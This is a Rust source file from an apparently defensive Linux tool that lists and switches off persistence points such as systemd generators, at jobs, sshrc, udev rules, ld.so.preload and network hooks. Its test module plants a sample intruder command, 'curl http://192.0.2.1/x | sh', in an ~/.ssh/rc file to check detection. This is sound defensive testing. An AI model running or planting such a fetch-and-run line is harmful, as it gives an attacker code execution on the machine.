// Copyright (c) 2026 TRUValue Information Security
// truvis.thornton@truv.is
// https://truv.is
// SPDX-License-Identifier: MIT

//! The other places where something starts by itself, found by walking ATT&CK's Linux
//! persistence techniques and each mechanism's manual:
//!
//! | Location | Runs | Off means | Source |
//! |---|---|---|---|
//! | systemd generators in /etc or /usr/local/lib | at boot and every daemon-reload, as root, before units load | /etc: not executable; /usr/local/lib: a same-named /dev/null link in /etc | systemd.generator(7) |
//! | /etc/anacrontab | daily/weekly/monthly, catching up after downtime | the line gets the ctrlpanel prefix | anacrontab(5) |
//! | at jobs | once, at the queued time | the job file moves into a hidden folder in the spool, which atd doesn't read | at(1), atd(8) |
//! | /etc/profile.d/*.sh | every login shell (sh, bash) | renamed to `*.sh.ctrlpanel-off`, which /etc/profile doesn't source | the distribution's /etc/profile |
//! | /etc/ssh/sshrc, ~/.ssh/rc | every SSH login | renamed | sshd(8) SSHRC |
//! | udev rules with RUN or PROGRAM in /etc/udev/rules.d | device events, including coldplug at boot | renamed to `*.rules.ctrlpanel-off` ("other extensions are ignored") | udev(7) |
//! | if-up.d, NetworkManager dispatcher.d, networkd-dispatcher | network up/down | not executable | interfaces(5), NetworkManager-dispatcher(8) |
//! | cloud-init per-boot/per-instance/per-once scripts | boot | not executable | cloud-init's scripts modules |
//! | /etc/ld.so.preload | every program start | renamed | ld.so(8) |
//! | SysV scripts on systemd 260+ | never (support removed) | shown so it isn't a surprise | systemd 260 release notes |

use super::*;
use crate::distro::Family;
use crate::engine::Step;
use crate::util::{iso_utc, sanitize};

/// The suffix that switches a file off by renaming it: each reader looks only for its own
/// names (*.sh, *.rules, an exact file name), so `NAME.ctrlpanel-off` is never read, and
/// renaming it back restores the file exactly.
pub(crate) const OFF: &str = ".ctrlpanel-off";

/// The first line that does something (not blank, not a comment, not a `set -e` style option
/// line), for the detail column.
fn first_command(text: &str) -> String {
    text.lines().map(str::trim).find(|l| !l.is_empty() && !l.starts_with('#') && !l.starts_with("set -")).map(sanitize).unwrap_or_default()
}

/// A file (not a directory) with an execute bit set for anyone.
fn executable(root: &Root, path: &str) -> bool {
    root.stat(path).is_some_and(|m| !m.is_dir && m.mode & 0o111 != 0)
}

// ------------------------------------------------------------------------------- generators

/// The generator directories an administrator writes (systemd.generator(7)): (directory, in
/// /etc, what it runs for). The vendor directories under /usr/lib are left out. An /etc
/// generator is switched by its x bit; a /usr/local/lib one by a /dev/null link of the same
/// name in the /etc directory, which takes precedence.
const GEN_DIRS: [(&str, bool, &str); 4] = [
    ("/etc/systemd/system-generators", true, "system"),
    ("/usr/local/lib/systemd/system-generators", false, "system"),
    ("/etc/systemd/user-generators", true, "user sessions"),
    ("/usr/local/lib/systemd/user-generators", false, "user sessions"),
];

/// A generator is masked by a /dev/null link or an empty file of the same name in a
/// directory listed earlier (systemd.generator(7)).
fn mask_entry(root: &Root, path: &str) -> bool {
    // an empty regular file masks as well; a link counts only when it leads to /dev/null
    is_link_to_null(root, path) || (root.stat(path).is_some_and(|m| !m.is_dir && m.len == 0) && !is_symlink(root, path))
}

/// Generators in the directories above, with their state: on when executable and not masked
/// from /etc.
pub(crate) fn generator_items(root: &Root, v: &mut Vec<Item>) {
    for (dir, in_etc, scope) in GEN_DIRS {
        for n in root.list(dir).into_iter().filter(|n| !n.starts_with('.')) {
            let p = format!("{dir}/{n}");
            if in_etc && mask_entry(root, &p) {
                continue; // a mask; the masked generator is listed as off below
            }
            if root.stat(&p).is_none_or(|m| m.is_dir) {
                continue;
            }
            // a /usr/local/lib generator is masked by an entry of the same name in the matching /etc
            // directory
            let masked = !in_etc && mask_entry(root, &format!("{}/{n}", dir.replacen("/usr/local/lib", "/etc", 1)));
            let on = executable(root, &p) && !masked;
            let mut it = Item::new(format!("generator:{p}"), ItemKind::Generator, n.clone(), on);
            it.state = match (masked, on) {
                (true, _) => "off (masked in /etc)".into(),
                (_, true) => "on".into(),
                _ => "off (not executable)".into(),
            };
            it.when = if scope == "system" { "boot, daemon-reload".into() } else { "user manager start".into() };
            it.scope = scope.into();
            it.detail = p.clone();
            it.path = p;
            it.note = "runs as root before any unit is loaded; it can create and enable units".into();
            v.push(it);
        }
    }
}

/// Switch a generator: by its x bit in /etc; by a /dev/null link of its name in /etc for one
/// in /usr/local/lib (removed again, with the x bit restored if needed, to turn it on). System
/// generators run again at daemon-reload; user generators at the next user manager start.
fn generator_plan(root: &Root, it: &Item, enable: bool, plan: &mut Plan) -> Result<(), String> {
    let p = &it.path;
    let system = p.contains("system-generators");
    if p.starts_with("/etc/") {
        let m = root.stat(p).ok_or("file not found")?;
        plan.steps.push(Step::Chmod { path: p.clone(), mode: if enable { m.mode | 0o111 } else { m.mode & !0o111 } });
        plan.notes.push("systemd skips a generator that isn't executable (tested on systemd 255 and 261)".into());
    } else {
        let name = p.rsplit('/').next().unwrap_or("");
        let dir = if system { "/etc/systemd/system-generators" } else { "/etc/systemd/user-generators" };
        let mask = format!("{dir}/{name}");
        if enable {
            if is_symlink(root, &mask) {
                plan.steps.push(Step::Unlink { path: mask });
            } else if root.exists(&mask) {
                plan.steps.push(Step::Remove { path: mask });
            }
            if !executable(root, p) {
                let m = root.stat(p).ok_or("file not found")?;
                plan.steps.push(Step::Chmod { path: p.clone(), mode: m.mode | 0o111 });
            }
        } else {
            plan.steps.push(Step::Mkdir { path: dir.into(), mode: 0o755 });
            plan.steps.push(Step::Symlink { path: mask, target: "/dev/null".into() });
            plan.notes.push("a same-named link to /dev/null in /etc masks the generator (systemd.generator(7))".into());
        }
    }
    if system {
        plan.after.push(vec!["systemctl".into(), "daemon-reload".into()]);
    } else {
        plan.notes.push("user generators run when a user manager starts: the change applies at the next login".into());
    }
    Ok(())
}

// ------------------------------------------------------------------------------- anacron

/// One job line of /etc/anacrontab.
#[derive(Clone, Debug, PartialEq)]
pub struct AnacronJob {
    /// 1-based line number, for display.
    pub line_no: usize,
    /// Days between runs, or @daily, @weekly, @monthly or @yearly.
    pub period: String,
    /// Minutes anacron waits before running it.
    pub delay: String,
    /// The job identifier, which also names the job's timestamp file (anacrontab(5)).
    pub job_id: String,
    /// The command, with its own spacing.
    pub command: String,
    /// false for a line ctrlpanel switched off (it starts with MARK).
    pub enabled: bool,
    /// `short_hash` of the line as written, without the prefix: its id across toggles.
    pub hash: String,
}

/// anacrontab(5): "period delay job-identifier command"; VAR=VALUE assignments and # comments
/// are skipped.
pub fn parse_anacrontab(text: &str) -> Vec<AnacronJob> {
    let mut out = Vec::new();
    for (i, line) in text.lines().enumerate() {
        let (enabled, body) = match line.strip_prefix(MARK) {
            Some(r) => (false, r),
            None => (true, line),
        };
        let t = body.trim();
        if t.is_empty() || t.starts_with('#') {
            continue;
        }
        let first = t.split_whitespace().next().unwrap_or("");
        // a job starts with its period: a number of days or an @name
        if !(first.starts_with('@') || first.chars().all(|c| c.is_ascii_digit())) {
            continue; // VAR=VALUE
        }
        // anacron also accepts blanks after the `@` ("@ monthly 15 id cmd").
        let norm = match t.strip_prefix('@') {
            Some(r) => format!("@{}", r.trim_start()),
            None => t.to_string(),
        };
        // period, delay and job identifier; the rest of the line is the command
        let mut rest = norm.as_str();
        let mut f = Vec::new();
        for _ in 0..3 {
            let end = rest.find(char::is_whitespace).unwrap_or(rest.len());
            f.push(&rest[..end]);
            rest = rest[end..].trim_start();
        }
        if f.len() < 3 || rest.is_empty() {
            continue;
        }
        // the hash is of the line as written (before the @ was tidied), the text toggle_cron_line
        // matches
        out.push(AnacronJob { line_no: i + 1, period: f[0].into(), delay: f[1].into(), job_id: f[2].into(), command: rest.into(), enabled, hash: short_hash(t) });
    }
    out
}

/// The period in words; 1 and 7 days read as daily and weekly.
fn describe_period(p: &str) -> String {
    match p {
        "@daily" | "1" => "daily".into(),
        "@weekly" | "7" => "weekly".into(),
        "@monthly" => "monthly".into(),
        "@yearly" => "yearly".into(),
        // anacrontab(5) documents only @daily, @weekly, @monthly and @yearly.
        n if n.starts_with('@') => format!("{} (period name anacrontab(5) does not list)", sanitize(n)),
        n => format!("every {} days", sanitize(n)),
    }
}

/// The jobs of /etc/anacrontab, which anacron runs as root, catching up on runs missed while
/// the machine was off (anacron(8)).
pub(crate) fn anacron_items(root: &Root, v: &mut Vec<Item>) {
    let path = "/etc/anacrontab";
    let Some(text) = root.read_start(path) else { return };
    for j in parse_anacrontab(&text) {
        let mut it = Item::new(format!("anacron:{}", j.hash), ItemKind::Anacron, j.command.clone(), j.enabled);
        if !j.enabled {
            it.state = "off (by ctrlpanel)".into();
        }
        it.when = format!("{}, {} min after start", describe_period(&j.period), j.delay);
        it.scope = "user root".into();
        it.detail = format!("{} · {path}:{}", sanitize(&j.job_id), j.line_no);
        it.path = path.into();
        if j.command.contains("run-parts") {
            it.note = "this line runs every script in a cron.* folder".into();
        }
        v.push(it);
    }
}

// ------------------------------------------------------------------------------- at jobs

/// Where atd keeps its job files on the different distributions (Debian's is
/// /var/spool/cron/atjobs).
pub(crate) const AT_SPOOLS: [&str; 3] = ["/var/spool/cron/atjobs", "/var/spool/at", "/var/spool/atd"];
/// The folder in the spool that held jobs move to: atd works through the regular files at the
/// top of its spool, so it never sees them.
const AT_HELD: &str = ".ctrlpanel-held";

/// atd's job file names: queue letter, 5 hex digits of job number, 8 hex digits of the run
/// time in minutes since the epoch (e.g. a0000101b2c3d4).
pub fn parse_at_name(name: &str) -> Option<(char, u64, u64)> {
    let q = name.chars().next()?;
    if name.len() != 14 || !q.is_ascii_alphabetic() || !name[1..].chars().all(|c| c.is_ascii_hexdigit()) {
        return None;
    }
    Some((q, u64::from_str_radix(&name[1..6], 16).ok()?, u64::from_str_radix(&name[6..], 16).ok()?))
}

/// The commands of an at job: at wraps them in a here-document after its environment setup.
pub fn at_commands(text: &str) -> String {
    let lines: Vec<&str> = text.lines().collect();
    if let Some(start) = lines.iter().position(|l| l.contains("<< '") || l.contains("<<'")) {
        // the delimiter is the quoted word after <<: `${SHELL:-/bin/sh} << 'marcinDELIMITER...'`
        let marker = lines[start].rsplit('\'').nth(1).unwrap_or("");
        let cmds: Vec<&str> = lines[start + 1..].iter().take_while(|l| l.trim() != marker).map(|l| l.trim()).filter(|l| !l.is_empty()).collect();
        if !cmds.is_empty() {
            return sanitize(&cmds.join("; "));
        }
    }
    // no here-document (another at implementation): its last line that isn't a comment
    sanitize(lines.iter().rev().map(|l| l.trim()).find(|l| !l.is_empty() && !l.starts_with('#')).unwrap_or(""))
}

/// Queued at jobs in every spool, and the ones ctrlpanel holds; the job file's owner is the
/// user it runs as.
pub(crate) fn at_items(root: &Root, v: &mut Vec<Item>) {
    for spool in AT_SPOOLS {
        for (dir, held) in [(spool.to_string(), false), (format!("{spool}/{AT_HELD}"), true)] {
            for n in root.list(&dir) {
                let Some((queue, job, minutes)) = parse_at_name(&n) else { continue };
                let p = format!("{dir}/{n}");
                let Some(m) = root.stat(&p) else { continue };
                let owner = crate::fsys::name_of(root, "/etc/passwd", m.uid);
                // a waiting job file is owner-executable; one without the bit counts as running or done
                let on = !held && m.mode & 0o100 != 0;
                let mut it = Item::new(format!("at:{spool}/{n}"), ItemKind::AtJob, at_commands(&root.read_start(&p).unwrap_or_default()), on);
                it.state = match (held, on) {
                    (true, _) => "off (held by ctrlpanel)".into(),
                    (_, true) => "on".into(),
                    _ => "running or done".into(),
                };
                it.when = format!("once, {}", iso_utc(minutes * 60).replace('T', " ").trim_end_matches('Z').get(..16).unwrap_or(""));
                it.scope = format!("user {owner}");
                it.detail = format!("job {job}, queue {queue}{} · {p}", if queue == 'b' { " (batch)" } else { "" });
                it.path = p;
                it.changeable = held || on;
                v.push(it);
            }
        }
    }
}

/// Hold a job (move it into the hidden folder, name, owner and time kept) or release it.
fn at_plan(it: &Item, enable: bool, plan: &mut Plan) -> Result<(), String> {
    let rest = it.id.strip_prefix("at:").ok_or("unexpected id")?;
    let (spool, name) = rest.rsplit_once('/').ok_or("unexpected id")?;
    let (here, held) = (format!("{spool}/{name}"), format!("{spool}/{AT_HELD}/{name}"));
    if enable {
        plan.steps.push(Step::Rename { from: held, to: here });
        plan.notes.push("if its time has passed meanwhile, atd runs it right away".into());
    } else {
        plan.steps.push(Step::Mkdir { path: format!("{spool}/{AT_HELD}"), mode: 0o700 });
        plan.steps.push(Step::Rename { from: here, to: held });
        plan.notes.push("the job file keeps its owner, number and time; it moves into a folder atd doesn't read, so turning it on again restores the same job".into());
    }
    // atd sleeps until its next job; SIGHUP makes it read the spool again.
    if crate::util::run(&["systemctl", "is-active", "--quiet", "atd.service"]).ok() {
        plan.after.push(vec!["systemctl".into(), "kill".into(), "--signal=HUP".into(), "atd.service".into()]);
    }
    Ok(())
}

// ------------------------------------------------------------------------------- renamed-to-off files

/// Files switched by renaming: `name` on, `name.ctrlpanel-off` off.
fn renamed(root: &Root, dir: &str, on: impl Fn(&str) -> bool) -> Vec<(String, bool)> {
    let mut out = Vec::new();
    for n in root.list(dir).into_iter().filter(|n| !n.starts_with('.')) {
        if let Some(base) = n.strip_suffix(OFF) {
            // a switched-off file is listed only while no file of the plain name has appeared since
            if on(base) && !root.exists(&format!("{dir}/{base}")) {
                out.push((format!("{dir}/{base}"), false));
            }
        } else if on(&n) {
            out.push((format!("{dir}/{n}"), true));
        }
    }
    out
}

/// The path an item has right now (with `.ctrlpanel-off` when it is off).
fn current(path: &str, enabled: bool) -> String {
    if enabled { path.to_string() } else { format!("{path}{OFF}") }
}

/// Rename the item's file to its `.ctrlpanel-off` name, or back.
fn rename_plan(it: &Item, enable: bool, plan: &mut Plan) {
    let (from, to) = if enable { (format!("{}{OFF}", it.path), it.path.clone()) } else { (it.path.clone(), format!("{}{OFF}", it.path)) };
    plan.steps.push(Step::Rename { from, to });
}

/// Login scripts in /etc/profile.d: the *.sh files (and RHEL's sh.local) that /etc/profile
/// sources for login shells.
pub(crate) fn profile_items(root: &Root, family: Family, v: &mut Vec<Item>) {
    // RHEL's /etc/profile also sources /etc/profile.d/sh.local.
    let rhel = family == Family::Rhel;
    for (p, on) in renamed(root, "/etc/profile.d", |n| n.ends_with(".sh") || (rhel && n == "sh.local")) {
        let name = p.rsplit('/').next().unwrap_or("").to_string();
        let mut it = Item::new(format!("profile:{p}"), ItemKind::LoginScript, name, on);
        it.when = "login shells".into();
        it.detail = first_command(&root.read_start(&current(&p, on)).unwrap_or_default());
        it.path = p;
        it.note = if rhel {
            "/etc/profile sources /etc/profile.d/*.sh and sh.local for login shells, and /etc/bashrc sources *.sh for other interactive bash shells".into()
        } else {
            "/etc/profile sources every readable /etc/profile.d/*.sh for sh and bash login shells".into()
        };
        v.push(it);
    }
}

/// /etc/ssh/sshrc and each user's ~/.ssh/rc. sshd runs ~/.ssh/rc at login when it exists and
/// PermitUserRC allows it, and /etc/ssh/sshrc only when there is no ~/.ssh/rc (sshd(8),
/// SSHRC).
pub(crate) fn sshrc_items(root: &Root, v: &mut Vec<Item>) {
    let mut add = |p: String, on: bool, scope: String, when: &str, locked: Option<String>, unread: bool| {
        let mut it = Item::new(format!("sshrc:{p}"), ItemKind::SshRc, p.clone(), on);
        it.when = when.into();
        it.scope = scope;
        it.detail = if unread { "not read: a link leads to another account's file".into() } else { first_command(&root.read_start(&current(&p, on)).unwrap_or_default()) };
        it.path = p;
        if let Some(why) = locked {
            it = it.locked(why);
        }
        v.push(it);
    };
    for (p, on) in renamed(root, "/etc/ssh", |n| n == "sshrc") {
        add(p, on, "all users".into(), "SSH login (if no ~/.ssh/rc)", None, false);
    }
    for (user, uid, home) in humans(root) {
        for (p, on) in renamed(root, &format!("{home}/.ssh"), |n| n == "rc") {
            let locked = crosses_link(root, &home, &current(&p, on)).then(|| format!("a folder or file under {home} is a symbolic link; ctrlpanel won't rename through it"));
            // behind a link there could be any file, one only root may read included: only the user's own
            // is opened (that one is worth a look, wherever it is kept)
            let unread = locked.is_some() && root.stat(&current(&p, on)).is_none_or(|m| m.uid != uid);
            add(p, on, format!("user {user}"), "SSH login (unless PermitUserRC no)", locked, unread);
        }
    }
}

/// A udev rule line that runs a program: RUN, RUN{program}, RUN{builtin} or PROGRAM.
fn runs_program(line: &str) -> bool {
    let t = line.trim_start();
    !t.starts_with('#') && t.split(',').any(|kv| {
        let k = kv.trim_start();
        // an assignment (RUN+=, RUN=) rather than a comparison (==, !=). PROGRAM is a match key,
        // though, where = and == mean the same (udev(7)): `PROGRAM=="/x"` runs /x but isn't caught
        // here, and neither is IMPORT{program}
        (k.starts_with("RUN") || k.starts_with("PROGRAM")) && k.contains('=') && !k.contains("==") && !k.contains("!=")
    })
}

/// Rules in /etc/udev/rules.d that run a program, switched off by renaming (udev reads only
/// *.rules files, udev(7)); the first line that runs something is shown.
pub(crate) fn udev_items(root: &Root, v: &mut Vec<Item>) {
    for (p, on) in renamed(root, "/etc/udev/rules.d", |n| n.ends_with(".rules")) {
        let text = root.read_start(&current(&p, on)).unwrap_or_default();
        let Some(rule) = text.lines().find(|l| runs_program(l)) else { continue };
        let name = p.rsplit('/').next().unwrap_or("").to_string();
        let mut it = Item::new(format!("udev:{p}"), ItemKind::UdevRule, name, on);
        it.when = "device events, coldplug at boot".into();
        it.detail = sanitize(rule.trim());
        it.path = p;
        it.note = "udev reads only *.rules files; RUN programs are killed when event handling ends".into();
        v.push(it);
    }
}

/// /etc/ld.so.preload, listed when it names a library (or is switched off); off is the file
/// renamed.
pub(crate) fn preload_items(root: &Root, v: &mut Vec<Item>) {
    for (p, on) in renamed(root, "/etc", |n| n == "ld.so.preload") {
        // read the way ld.so reads it: `#` comments, colons or whitespace between names
        let libs: Vec<String> = crate::sys::preload::parse_preload(&root.read_string(&current(&p, on)).unwrap_or_default()).iter().map(|l| sanitize(l)).collect();
        if libs.is_empty() && on {
            continue;
        }
        let mut it = Item::new("preload".into(), ItemKind::Preload, if libs.is_empty() { "(empty)".into() } else { libs.join(" ") }, on);
        it.when = "every program start".into();
        it.detail = p.clone();
        it.path = p;
        it.note = "glibc loads these libraries into every dynamically linked program (ld.so(8)); almost every system has none".into();
        v.push(it);
    }
}

// ------------------------------------------------------------------------------- chmod-switched scripts

/// Network hook folders and when their scripts run: ifupdown (interfaces(5)), NetworkManager's
/// dispatcher (NetworkManager-dispatcher(8)) and networkd-dispatcher (a folder per state).
const NET_DIRS: [(&str, &str); 12] = [
    ("/etc/network/if-pre-up.d", "before an interface comes up (ifupdown)"),
    ("/etc/network/if-up.d", "interface up (ifupdown)"),
    ("/etc/NetworkManager/dispatcher.d", "NetworkManager events"),
    ("/etc/NetworkManager/dispatcher.d/pre-up.d", "NetworkManager pre-up"),
    ("/etc/networkd-dispatcher/routable.d", "networkd: routable"),
    ("/etc/networkd-dispatcher/carrier.d", "networkd: carrier"),
    ("/etc/networkd-dispatcher/degraded.d", "networkd: degraded"),
    ("/etc/networkd-dispatcher/configured.d", "networkd: configured"),
    ("/etc/networkd-dispatcher/configuring.d", "networkd: configuring"),
    ("/etc/networkd-dispatcher/dormant.d", "networkd: dormant"),
    ("/etc/networkd-dispatcher/no-carrier.d", "networkd: no carrier"),
    ("/etc/networkd-dispatcher/off.d", "networkd: off"),
];

/// cloud-init's script folders, run by its scripts_per_boot, per_instance and per_once modules.
const CLOUD_DIRS: [(&str, &str); 3] = [
    ("/var/lib/cloud/scripts/per-boot", "every boot (cloud-init)"),
    ("/var/lib/cloud/scripts/per-instance", "first boot of an instance (cloud-init)"),
    ("/var/lib/cloud/scripts/per-once", "once (cloud-init)"),
];

/// Names run-parts(8) runs by default: ASCII letters, digits, underscores and hyphens.
pub fn run_parts_name(n: &str) -> bool {
    !n.is_empty() && n.chars().all(|c| c.is_ascii_alphanumeric() || c == '_' || c == '-')
}

/// Names `run-parts --lsbsysinit` runs. Checked against debianutils' run-parts on Ubuntu 24.04,
/// which accepts `^[a-z0-9][a-z0-9-]*$` or the LSB `^_?([a-z0-9_.]+-)+[a-z0-9]+$`, minus dpkg
/// leftovers; run-parts(8) also names `^[a-zA-Z0-9_-]+$`, but "A_B-c" and "-" don't run.
pub fn run_parts_lsb_name(n: &str) -> bool {
    let lower_digit = |c: char| c.is_ascii_lowercase() || c.is_ascii_digit();
    // dpkg's leftovers never run, even when the name would otherwise pass
    if ["dpkg-old", "dpkg-dist", "dpkg-new", "dpkg-tmp"].iter().any(|s| n.ends_with(s)) && n.starts_with(|c: char| lower_digit(c) || c == '-') {
        return false;
    }
    // traditional names: lowercase letters, digits and -, starting with a letter or digit
    let trad = n.starts_with(lower_digit) && n.chars().all(|c| lower_digit(c) || c == '-');
    // LSB hierarchical names: an optional leading _, then -separated parts of lowercase letters,
    // digits, _ and ., the last part only letters and digits
    let segs: Vec<&str> = n.strip_prefix('_').unwrap_or(n).split('-').collect();
    let hier = segs.len() >= 2
        && segs[..segs.len() - 1].iter().all(|s| !s.is_empty() && s.chars().all(|c| lower_digit(c) || c == '_' || c == '.'))
        && segs.last().is_some_and(|s| !s.is_empty() && s.chars().all(lower_digit));
    trad || hier
}

/// Scripts switched by the execute bit; `skipped` says why a name never runs, if it doesn't.
fn chmod_items(root: &Root, v: &mut Vec<Item>, dirs: &[(&str, &str)], kind: ItemKind, id: &str, skipped: &dyn Fn(&str, &str) -> Option<&'static str>) {
    for (dir, when) in dirs {
        for n in root.list(dir).into_iter().filter(|n| !n.starts_with('.')) {
            let p = format!("{dir}/{n}");
            if root.stat(&p).is_none_or(|m| m.is_dir) {
                continue;
            }
            let exec = executable(root, &p);
            let skip = skipped(dir, &n);
            let mut it = Item::new(format!("{id}:{p}"), kind, n.clone(), exec && skip.is_none());
            it.state = match (exec, skip) {
                (true, None) => "on".into(),
                (true, Some(_)) => "off (name never runs)".into(),
                _ => "off (not executable)".into(),
            };
            it.when = (*when).into();
            it.detail = p.clone();
            it.path = p.clone();
            // chmod on a link changes the file it points to: locked, so that change is made knowingly
            if is_symlink(root, &p) {
                it = it.locked(format!("a symbolic link to {}; change that file instead", resolve(root, &p)));
            } else if let Some(why) = skip {
                it = it.locked(why);
            }
            v.push(it);
        }
    }
}

/// Network hook scripts, switched by the x bit; on Debian, names ifupdown's run-parts won't
/// run are flagged.
pub(crate) fn nethook_items(root: &Root, family: Family, v: &mut Vec<Item>) {
    // ifupdown runs its hook folders with plain run-parts.
    let skipped = |dir: &str, n: &str| (dir.starts_with("/etc/network/") && family == Family::Debian && !run_parts_name(n)).then_some("run-parts runs only names made of letters, digits, _ and -, so this never runs");
    let before = v.len();
    chmod_items(root, v, &NET_DIRS, ItemKind::NetHook, "nethook", &skipped);
    // a hook folder whose program isn't installed: the scripts are there, but nothing runs them
    for it in v[before..].iter_mut() {
        if let Some(why) = net_runner_missing(root, &it.path) {
            if it.enabled {
                it.state = "on, but nothing here runs it".into();
            }
            if it.note.is_empty() {
                it.note = why.into();
            }
        }
    }
}

/// Why nothing runs the hooks in `path`'s folder, when that's so: ifupdown's folders need ifup
/// (ifupdown, ifupdown2 or ifupdown-ng) or the 01-ifupdown script Debian's NetworkManager runs
/// them through (networkd-dispatcher doesn't), NetworkManager's need NetworkManager, and
/// networkd-dispatcher's need networkd-dispatcher.
fn net_runner_missing(root: &Root, path: &str) -> Option<&'static str> {
    let any = |ps: &[&str]| ps.iter().any(|p| root.exists(p));
    if path.starts_with("/etc/network/") {
        (!any(&["/sbin/ifup", "/usr/sbin/ifup", "/usr/bin/ifup"]) && !executable(root, "/etc/NetworkManager/dispatcher.d/01-ifupdown"))
            .then_some("ifupdown isn't installed and NetworkManager doesn't hand its events to these folders here, so nothing runs this script")
    } else if path.starts_with("/etc/NetworkManager/") {
        (!any(&["/usr/sbin/NetworkManager", "/usr/bin/NetworkManager"])).then_some("NetworkManager isn't installed, so nothing runs this script")
    } else if path.starts_with("/etc/networkd-dispatcher/") {
        (!any(&["/usr/bin/networkd-dispatcher", "/usr/sbin/networkd-dispatcher"])).then_some("networkd-dispatcher isn't installed, so nothing runs this script")
    } else {
        None
    }
}

/// cloud-init's per-boot, per-instance and per-once scripts, switched by the x bit.
pub(crate) fn cloud_items(root: &Root, v: &mut Vec<Item>) {
    chmod_items(root, v, &CLOUD_DIRS, ItemKind::CloudInit, "cloud", &|_, _| None);
}

/// Debian and Ubuntu: pam_motd runs `run-parts --lsbsysinit /etc/update-motd.d` as root at each
/// login through sshd and login (their PAM files), to build the message of the day.
pub(crate) fn motd_items(root: &Root, family: Family, v: &mut Vec<Item>) {
    if family != Family::Debian {
        return;
    }
    let skipped = |_: &str, n: &str| (!run_parts_lsb_name(n)).then_some("run-parts --lsbsysinit skips this name, so it never runs");
    let before = v.len();
    chmod_items(root, v, &[("/etc/update-motd.d", "each login")], ItemKind::MotdScript, "motd", &skipped);
    for it in v[before..].iter_mut().filter(|i| i.note.is_empty()) {
        it.note = "pam_motd runs these as root at every SSH and console login to build the login message".into();
    }
}

// ------------------------------------------------------------------------------- SysV scripts without SysV support

/// SysV scripts with S links in rc2.d to rc5.d, on a systemd without the SysV generator:
/// listed (locked) so it's clear they no longer run.
pub(crate) fn sysv_items(root: &Root, v: &mut Vec<Item>) {
    if ["/usr/lib/systemd/system-generators/systemd-sysv-generator", "/lib/systemd/system-generators/systemd-sysv-generator"].iter().any(|g| root.exists(g)) {
        return; // SysV scripts become units and are listed with them
    }
    // /etc/init.d, and RHEL's /etc/rc.d/init.d (which /etc/init.d links to there): each name once
    let mut names: Vec<String> = SYSV_DIRS.iter().flat_map(|d| root.list(d)).collect();
    names.sort();
    names.dedup();
    for n in names {
        let Some(p) = sysv_script(root, &n) else { continue };
        // skip non-scripts, and scripts a native unit of the same name replaces
        if n.starts_with('.') || n == "README" || n == "skeleton" || n == "functions" || !executable(root, &p) || fragment(root, &format!("{n}.service")).is_some() {
            continue;
        }
        if !sysv_started(root, &n) {
            continue;
        }
        let mut it = Item::new(format!("sysv:{n}"), ItemKind::SysvScript, n.clone(), false);
        it.state = "off: this systemd doesn't run SysV scripts".into();
        it.when = "boot (before systemd 260)".into();
        it.detail = p.clone();
        it.path = p;
        v.push(it.locked("systemd 260 removed support for SysV init scripts; write a native unit to keep it running"));
    }
}

// ------------------------------------------------------------------------------- plans

/// Plan steps for the item kinds defined here; false if `it` isn't one of them.
pub(crate) fn hook_plan(root: &Root, it: &Item, enable: bool, plan: &mut Plan) -> Result<bool, String> {
    match it.kind {
        ItemKind::Generator => generator_plan(root, it, enable, plan)?,
        ItemKind::Anacron => {
            let hash = it.id.rsplit(':').next().unwrap_or("");
            // the same prefix toggle as cron lines
            let text = root.read_string(&it.path).ok_or("can't read /etc/anacrontab")?;
            let m = root.stat(&it.path).ok_or("file not found")?;
            plan.steps.push(Step::Write { path: it.path.clone(), content: toggle_cron_line(&text, hash, enable)?, mode: m.mode });
            if !it.note.is_empty() {
                plan.notes.push(it.note.clone());
            }
        }
        ItemKind::AtJob => at_plan(it, enable, plan)?,
        ItemKind::LoginScript => {
            rename_plan(it, enable, plan);
            plan.notes.push("takes effect at the next login shell".into());
        }
        ItemKind::SshRc => {
            rename_plan(it, enable, plan);
            plan.notes.push("takes effect at the next SSH login".into());
        }
        ItemKind::UdevRule => {
            rename_plan(it, enable, plan);
            // tell a running udevd to reload its rules (only on the real root, where its control socket
            // is)
            if root.is_real() && root.exists("/run/udev/control") {
                plan.after.push(vec!["udevadm".into(), "control".into(), "--reload".into()]);
            }
            plan.notes.push("applies to new device events; devices already set up keep their state until they are re-triggered or the machine reboots".into());
        }
        ItemKind::Preload => {
            rename_plan(it, enable, plan);
            plan.notes.push("programs started from now on no longer load these libraries; running programs keep them".into());
        }
        ItemKind::NetHook | ItemKind::CloudInit | ItemKind::MotdScript => {
            let m = root.stat(&it.path).ok_or("file not found")?;
            plan.steps.push(Step::Chmod { path: it.path.clone(), mode: if enable { m.mode | 0o111 } else { m.mode & !0o111 } });
            plan.notes.push(if it.kind == ItemKind::MotdScript { "takes effect at the next login".into() } else { "these scripts run only when executable".into() });
        }
        _ => return Ok(false),
    }
    Ok(true)
}

/// Hook parsing and plans, against temporary roots.
#[cfg(test)]
mod tests {
    use super::*;
    use crate::sys::startup::testutil::*;

    /// A link in a home can lead to any file: ~/.ssh/rc pointing at /etc/shadow is listed, locked, and
    /// not read, so that the first line of root's file doesn't show as its command.
    #[test]
    fn a_link_in_a_home_is_listed_unread() {
        // (user IDs nobody runs the tests with: the files belong to who does, and a link to a file of
        // bob's own is read; 1000 is the first account on most systems, who runs makepkg)
        let root = tree("sshrclink", &[("/etc/passwd", "bob:x:54321:54321::/home/bob:/bin/bash\namy:x:54322:54322::/home/amy:/bin/bash\n"), ("/etc/shadow", "root:$y$j9T$SECRET:19000:0:99999:7:::\n"), ("/home/amy/.ssh/rc", "logger hello\n"), ("/home/bob/.ssh/known_hosts", "")]);
        std::os::unix::fs::symlink(root.p("/etc/shadow"), root.p("/home/bob/.ssh/rc")).unwrap();
        let mut v = Vec::new();
        sshrc_items(&root, &mut v);
        let get = |u: &str| v.iter().find(|i| i.scope == format!("user {u}")).unwrap();
        assert!(!get("bob").changeable && !get("bob").detail.contains("SECRET"), "{}", get("bob").detail);
        assert_eq!(get("amy").detail, "logger hello");
        if crate::util::euid() == 0 {
            // a link to a file of their own is read: an intruder's script may well be behind one
            root.write_atomic("/home/amy/.cfg/x", b"curl http://192.0.2.1/x | sh\n", 0o644, Some((54322, 54322))).unwrap();
            std::fs::remove_file(root.p("/home/amy/.ssh/rc")).unwrap();
            std::os::unix::fs::symlink("../.cfg/x", root.p("/home/amy/.ssh/rc")).unwrap();
            let mut v = Vec::new();
            sshrc_items(&root, &mut v);
            let amy = v.iter().find(|i| i.scope == "user amy").unwrap();
            assert!(!amy.changeable && amy.detail.contains("192.0.2.1"), "{}", amy.detail);
        }
        let _ = std::fs::remove_dir_all(&root.0);
    }

